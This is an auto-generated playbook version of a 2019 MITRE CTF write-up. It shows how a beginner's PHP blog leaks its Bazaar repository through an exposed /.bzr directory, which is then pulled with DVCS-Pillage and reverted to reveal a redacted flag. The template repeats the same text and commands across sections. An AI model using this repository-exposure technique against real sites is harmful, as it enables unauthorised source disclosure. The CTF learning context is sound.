# My First Blog

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-62CD5566151F46D6`
> Repository: Dvd848/CTFs
> Original path: 2019_MITRE_CTF/My_First_Blog.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_MITRE_CTF/My_First_Blog.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2019 MITRE CTF
**Difficulty:** 

## Description

A link to a website containing the following text was provided: My Blog Just a spot for me to talk about how much I love Canonical I love Canonical As someone who is just getting started with Linux, I love Canonical. They build the easiest to use Linux distribution I can find, and they build so many useful tools. So far I've tried out Juju - The worlds best configuration management tool! Bazaar- The worlds best version control! Ubuntu - The worlds best OS! Launchpad - GitHub? Gross! Learning PHP recently learned about PHP and I can't stop switching everything over to it. In fact, this bldg is now powered by PHP, I think!! changed the file extension at least, and added a little PHP code below here. That should pretty much do it right? I have the PHP code commented out for now since I cant seem to get it to work right. I'll have to look into it later.

## Concept

A link to a website containing the following text was provided: My Blog Just a spot for me to talk about how much I love Canonical I love Canonical As someone who is just getting started with Linux, I love Canonical. They build the easiest to use Linux distribution I can find, and they build so many useful tools. So far I've tried out Juju - The worlds best configuration management tool! Bazaar- The worlds best version control! Ubuntu - The worlds best OS! Launchpad - GitHub? Gross! Learning PHP recently learned about PHP and I can't stop switching everything over to it. In fact, this bldg is now powered by PHP, I think!! changed the file extension at least, and added a little PHP code below here. That should pretty much do it right? I have the PHP code commented out for now since I cant seem to get it to work right. I'll have to look into it later.

## Objective

Reproduce the documented solution for My First Blog and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:
- Solution: (command 2)
- Solution: (command 3)

## Tools

file, git

## Phases

### exploitation: Solution:

This blog seems to be written by a beginner making his first steps in the development world. It's a classic beginner's mistake to upload source control files to the web, making them world-accessible. He is using Bazaar (which is similar to git) - and by trying to access known Bazaar files under "/.bzr" we are able to get a successful response. Now we can use a script like DVCS-Pillage to download the repository: We get the following directory structure: Let's check out the revision log: Just one

```bash
root@kali:/media/sf_CTFs/mitre/blog# tree -al {target_ip}/
{target_ip}/
└── .bzr
    ├── branch
    │   ├── branch.conf
    │   ├── format
    │   ├── last-revision
    │   └── tags
    ├── branch-format
    ├── checkout
    │   ├── conflicts
    │   ├── dirstate
    │   ├── format
    │   ├── lock
    │   ├── merge-hashes
    │   └── views
    └── repository
        ├── format
        ├── indices
        │   ├── c325a543411b3717bd63b6cc879e3d50.cix
        │   ├── c325a543411b3717bd63b6cc879e3d50.iix
        │   ├── c325a543411b3717bd63b6cc879e3d50.rix
        │   └── c325a543411b3717bd63b6cc879e3d50.tix
        ├── pack-names
        └── packs
            └── c325a543411b3717bd63b6cc879e3d50.pack
```

**Expected:** ~/utils/DVCS-Pillage/bzpillage.sh {target_ip}
...
root@kali:/media/sf_CTFs/mitre/blog/{target_ip}# bzr revert -r 1
  * index.php

### exploitation: Solution: (command 2)

This blog seems to be written by a beginner making his first steps in the development world. It's a classic beginner's mistake to upload source control files to the web, making them world-accessible. He is using Bazaar (which is similar to git) - and by trying to access known Bazaar files under "/.bzr" we are able to get a successful response. Now we can use a script like DVCS-Pillage to download the repository: We get the following directory structure: Let's check out the revision log: Just one

```bash
root@kali:/media/sf_CTFs/mitre/blog/{target_ip}# bzr log
------------------------------------------------------------
revno: 1
committer: BZR Lover
branch nick: filePathTraversalEasy
timestamp: Thu 2018-12-06 13:48:25 -0500
message:
  BZR is so cool!
```

**Expected:** ~/utils/DVCS-Pillage/bzpillage.sh {target_ip}
...
root@kali:/media/sf_CTFs/mitre/blog/{target_ip}# bzr revert -r 1
  * index.php

### exploitation: Solution: (command 3)

This blog seems to be written by a beginner making his first steps in the development world. It's a classic beginner's mistake to upload source control files to the web, making them world-accessible. He is using Bazaar (which is similar to git) - and by trying to access known Bazaar files under "/.bzr" we are able to get a successful response. Now we can use a script like DVCS-Pillage to download the repository: We get the following directory structure: Let's check out the revision log: Just one

```bash
root@kali:/media/sf_CTFs/mitre/blog/{target_ip}# cat index.php | grep MCA
                // Flag is <REDACTED_FLAG>
```

**Expected:** ~/utils/DVCS-Pillage/bzpillage.sh {target_ip}
...
root@kali:/media/sf_CTFs/mitre/blog/{target_ip}# bzr revert -r 1
  * index.php

## Source

- Repository: `Dvd848/CTFs`
- Path: `2019_MITRE_CTF/My_First_Blog.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_MITRE_CTF/My_First_Blog.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
